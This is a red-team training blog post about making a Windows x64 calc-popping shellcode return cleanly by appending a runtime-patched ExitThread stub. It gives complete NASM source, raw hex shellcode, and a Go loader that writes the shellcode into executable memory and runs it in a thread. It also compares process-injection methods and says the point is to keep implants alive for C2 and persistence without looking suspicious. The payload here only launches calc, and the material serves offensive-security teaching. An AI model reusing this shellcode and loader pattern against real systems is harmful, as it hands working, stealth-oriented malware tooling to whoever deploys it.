

# Windows Server 2025 x64 Calc Shellcode

> Built by White Knight Labs for the WKL training courses.
>
> Author: **Stigs**

# Why Your Shellcode Crashes After `WinExec` Returns (and How to Fix It)

If you've ever run a position-independent calc-popper and watched your loader die with `0xC0000005 (ACCESS_VIOLATION)` the instant after calc appears, you're not alone. The shellcode "worked" -- calculator is right there on screen -- but the host process is gone. That's a problem if you need the process alive for C2, for persistence, or just to not look suspicious in Process Explorer.

This post walks through the root cause and a clean 15-byte fix that patches in at runtime with zero hardcoded addresses.

---

## The Problem

Take the classic x64 WinExec calc-popper from [Exploit-DB 51634](https://www.exploit-db.com/shellcodes/51634). It does exactly three things:

1. Walks the PEB to find `kernel32.dll`
2. Resolves `WinExec` via ROR-13 export hashing
3. Calls `WinExec("calc.exe", SW_SHOWNORMAL)`

And then... nothing. There is no cleanup. No return to a safe address. No thread exit. After `WinExec` returns, RIP advances into whatever garbage sits after the last `call rax` instruction. On a good day that's `0xCC` (int3) and you get a breakpoint exception. On a normal day it's `0x00` or unmapped memory and you get:

```
Exception Code: 0xC0000005 (ACCESS_VIOLATION)
```

If the shellcode ran on the main thread (via `syscall.SyscallN`, a callback like `EnumSystemLocalesA`, or any direct call), that crash takes out the entire process.

If it ran via `CreateThread` / `CreateRemoteThread`, it only kills that thread -- but the unhandled exception still triggers crash reporting, potentially generates a dump file, and looks terrible in any monitoring.

## Why It Happens

Here's the tail end of the shellcode. After `WinExec` returns, execution falls straight off the end:

```nasm
    sub     rsp, 0x28           ; shadow space for x64 ABI
    call    rax                 ; WinExec("calc.exe", 1)
    ; --- nothing here ---
    ; RIP keeps going into whatever bytes follow in memory
```

There is no `ret` to return to (the stack is trashed from the string pushes). There is no `ExitThread` or `ExitProcess` call. The author assumed the shellcode would be the last thing that ever runs in the process -- or didn't care. For a one-shot exploit payload, that's fine. For a loader or implant that needs to survive, it's fatal.

## The Fix: ExitThread Epilogue

The cleanest fix is to append a stub that calls `ExitThread(0)` immediately after `WinExec` returns. This terminates only the shellcode's thread and leaves the host process untouched.

The catch: `ExitThread` is in `kernel32.dll`, and its address changes every boot (ASLR). We can't hardcode it. But we can use a placeholder and patch it at runtime from the loader -- the loader already has kernel32 mapped and can resolve the address trivially.

### The 15-Byte Stub

```nasm
; --- ExitThread(0) epilogue ---
mov     rax, 0x4141414141414141    ; placeholder (patched at runtime)
xor     rcx, rcx                    ; dwExitCode = 0
call    rax                         ; ExitThread(0)
```

```
48 b8 41 41 41 41 41 41 41 41    ; mov rax, imm64
48 31 c9                          ; xor rcx, rcx
ff d0                             ; call rax
```

The 8 `0x41` bytes at offset 2-9 of the stub (absolute offset 171-178 in the full shellcode) are the patch target. The loader overwrites them with the real `ExitThread` address before making the memory executable.

### Why This Works for Remote Injection Too

`kernel32.dll` is mapped at the **same base address** in every process within a single boot session. ASLR randomizes the base once at boot, but every process after that gets the same mapping. So if you resolve `ExitThread` in your injector process and write that address into shellcode destined for a remote process, the address is valid there too. No need for a second PEB walk inside the shellcode.

## Full Shellcode

### NASM (184 bytes)

```nasm
BITS 64

; ============================================================
; Stage 1 - Walk the PEB to find kernel32.dll base
; ============================================================
    xor     rdx, rdx
    mov     rax, gs:[rdx+0x60]          ; PEB via TEB
    mov     rsi, [rax+0x18]             ; PEB->Ldr
    mov     rsi, [rsi+0x20]             ; InMemoryOrderModuleList (1st = exe)
    mov     r9,  [rsi]                  ; 2nd entry (ntdll)
    mov     r9,  [r9]                   ; 3rd entry (kernel32)
    mov     r9,  [r9+0x20]             ; DllBase
    jmp     find_winexec

; ============================================================
; Stage 2 - ROR-13 hash-based export resolution
;   r9  = module base
;   r8d = target hash
;   returns: rax = function VA
; ============================================================
resolve_function:
    mov     ecx, [r9+0x3c]             ; e_lfanew
    xor     r15, r15
    mov     r15b, 0x88
    add     r15, r9
    add     r15, rcx                    ; -> Export Directory RVA in PE header
    mov     r15d, [r15]                 ; Export Directory RVA
    add     r15, r9                     ; Export Directory VA

    mov     ecx,  [r15+0x18]           ; NumberOfNames
    mov     r14d, [r15+0x20]           ; AddressOfNames RVA
    add     r14, r9                     ; AddressOfNames VA

.loop_names:
    jrcxz   .found
    dec     ecx
    xor     rsi, rsi

.hash_name:
    mov     esi, [r14+rcx*4]           ; name RVA
    add     rsi, r9                     ; name VA
    xor     rax, rax
    xor     rdx, rdx
    cld

.hash_loop:
    lodsb
    test    al, al
    jz      .hash_done
    ror     edx, 0x0d
    add     edx, eax
    jmp     .hash_loop

.hash_done:
    cmp     edx, r8d
    jne     .loop_names

.found:
    mov     r10d, [r15+0x24]           ; AddressOfNameOrdinals RVA
    add     r10, r9
    movzx   ecx, word [r10+rcx*2]      ; ordinal
    mov     r11d, [r15+0x1c]           ; AddressOfFunctions RVA
    add     r11, r9
    mov     eax, [r11+rcx*4]           ; function RVA
    add     rax, r9                     ; function VA
    ret

    ret                                 ; padding

; ============================================================
; Stage 3 - Resolve WinExec and call it
; ============================================================
find_winexec:
    mov     r8d, 0x0e8afe98            ; ROR-13 hash of "WinExec"
    call    resolve_function

    xor     rcx, rcx
    push    rcx                         ; null terminator
    mov     rcx, 0x6578652e636c6163    ; "calc.exe" (little-endian)
    push    rcx
    lea     rcx, [rsp]                  ; lpCmdLine
    xor     rdx, rdx
    inc     rdx                         ; SW_SHOWNORMAL
    sub     rsp, 0x28                   ; shadow space
    call    rax                         ; WinExec("calc.exe", 1)

; ============================================================
; Stage 4 - ExitThread(0) epilogue (runtime-patched)
; ============================================================
    mov     rax, 0x4141414141414141    ; PATCHED with real ExitThread addr
    xor     rcx, rcx                    ; exit code 0
    call    rax                         ; ExitThread(0)
```

### Hex (184 bytes, continuous)

```
4831d265488b4260488b7018488b76204c8b0e4d8b094d8b4920eb63418b493c4d31ff41b7884d01cf4901cf458b3f4d01cf418b4f18458b77204d01cee33fffc94831f6418b348e4c01ce4831c04831d2fcac84c07407c1ca0d01c2ebf44439c275da458b57244d01ca410fb70c4a458b5f1c4d01cb418b048b4c01c8c3c341b898fe8a0ee892ffffff4831c95148b963616c632e65786551488d0c244831d248ffc24883ec28ffd048b841414141414141414831c9ffd0
```

### Hex (formatted, 16 bytes/line)

```
Offset  Hex                                              ASCII
------  -----------------------------------------------  ----------------
0x000   48 31 d2 65 48 8b 42 60  48 8b 70 18 48 8b 76 20   H1.eH.B`H.p.H.v
0x010   4c 8b 0e 4d 8b 09 4d 8b  49 20 eb 63 41 8b 49 3c   L..M..M.I .cA.I<
0x020   4d 31 ff 41 b7 88 4d 01  cf 49 01 cf 45 8b 3f 4d   M1.A..M..I..E.?M
0x030   01 cf 41 8b 4f 18 45 8b  77 20 4d 01 ce e3 3f ff   ..A.O.E.w M...?.
0x040   c9 48 31 f6 41 8b 34 8e  4c 01 ce 48 31 c0 48 31   .H1.A.4.L..H1.H1
0x050   d2 fc ac 84 c0 74 07 c1  ca 0d 01 c2 eb f4 44 39   .....t........D9
0x060   c2 75 da 45 8b 57 24 4d  01 ca 41 0f b7 0c 4a 45   .u.E.W$M..A...JE
0x070   8b 5f 1c 4d 01 cb 41 8b  04 8b 4c 01 c8 c3 c3 41   ._..M..A..L....A
0x080   b8 98 fe 8a 0e e8 92 ff  ff ff 48 31 c9 51 48 b9   ..........H1.QH.
0x090   63 61 6c 63 2e 65 78 65  51 48 8d 0c 24 48 31 d2   calc.exeQH..$H1.
0x0A0   48 ff c2 48 83 ec 28 ff  d0                         H..H..(.
                                                            --- epilogue ---
0x0A9   48 b8 41 41 41 41 41 41  41 41                      H.AAAAAAAA
0x0B3   48 31 c9                                            H1.
0x0B6   ff d0                                               ..
```

## Loader Example (Go)

The patch is three lines. Resolve `ExitThread`, write the address into the shellcode at the known offset, done.

```go
var (
    kernel32       = windows.NewLazySystemDLL("kernel32.dll")
    procExitThread = kernel32.NewProc("ExitThread")
)

// shellcode is the 184-byte array with 0x41 placeholders at [171:179].
func patchExitThread() {
    addr := procExitThread.Addr()
    binary.LittleEndian.PutUint64(shellcode[171:179], uint64(addr))
}
```

Call `patchExitThread()` before copying the shellcode into executable memory. The full sequence:

```go
func main() {
    patchExitThread()

    mem, _ := windows.VirtualAlloc(0, uintptr(len(shellcode)),
        windows.MEM_COMMIT|windows.MEM_RESERVE,
        windows.PAGE_EXECUTE_READWRITE)

    copy(unsafe.Slice((*byte)(unsafe.Pointer(mem)), len(shellcode)), shellcode)

    // CreateThread so ExitThread only kills the shellcode thread
    h, _, _ := procCreateThread.Call(0, 0, mem, 0, 0, 0)
    windows.WaitForSingleObject(windows.Handle(h), windows.INFINITE)
    windows.CloseHandle(windows.Handle(h))

    fmt.Println("[+] shellcode thread exited cleanly, loader still alive")
}
```

> **Important:** Use `CreateThread` + `WaitForSingleObject`, not `syscall.SyscallN`. If you call the shellcode directly via `SyscallN`, it runs on the Go main thread -- and `ExitThread` will kill it, taking your whole program down. The separate thread is what makes the epilogue safe.

## Execution Contexts and Caveats

| Context | ExitThread Behavior | Notes |
|---|---|---|
| `CreateThread` (local) | Kills shellcode thread only. Loader survives. | Ideal case. |
| `CreateRemoteThread` | Kills remote thread only. Target process survives. | kernel32 base is the same across processes per boot -- patched address is valid remotely. |
| `QueueUserAPC` | Kills the thread that delivered the APC. | If that was the target's main/UI thread, the target process may exit. Expected behavior for APC injection. |
| `syscall.SyscallN` (direct call) | **Kills the calling thread (your main thread).** | Don't do this. Use CreateThread instead. |
| Callback (`EnumSystemLocalesA`, etc.) | Kills the callback thread, which is usually the main thread. | Same problem as SyscallN. |
| Module stomping (`VirtualProtect` + overwrite .text) | Use `CreateThread` pointing at the stomped region. | If you `SyscallN` into the stomped address, ExitThread kills your main thread. |

## Why Not Just Add `ExitProcess`?

Because `ExitProcess` kills everything. If you're injecting into a remote process, you don't want to terminate the host. If you're running locally, you probably want your loader to keep running (for cleanup, C2 callbacks, persistence, etc.). `ExitThread` is surgical -- it terminates only the thread executing the shellcode and leaves everything else untouched.

## Why Not Add a Second PEB Walk Inside the Shellcode?

You could. The original shellcode already walks the PEB to find `WinExec`, so you could duplicate that logic for `ExitThread`. But that adds ~50 bytes of position-independent code for something the loader can solve in 3 lines. The runtime patch approach keeps the shellcode small and the complexity in the loader where it belongs.

---

*This came up while building lab solutions for a malware development course. Every shellcode lab worked perfectly in isolation but crashed the loader process the instant the payload returned. Four labs, same root cause, same 15-byte fix.*
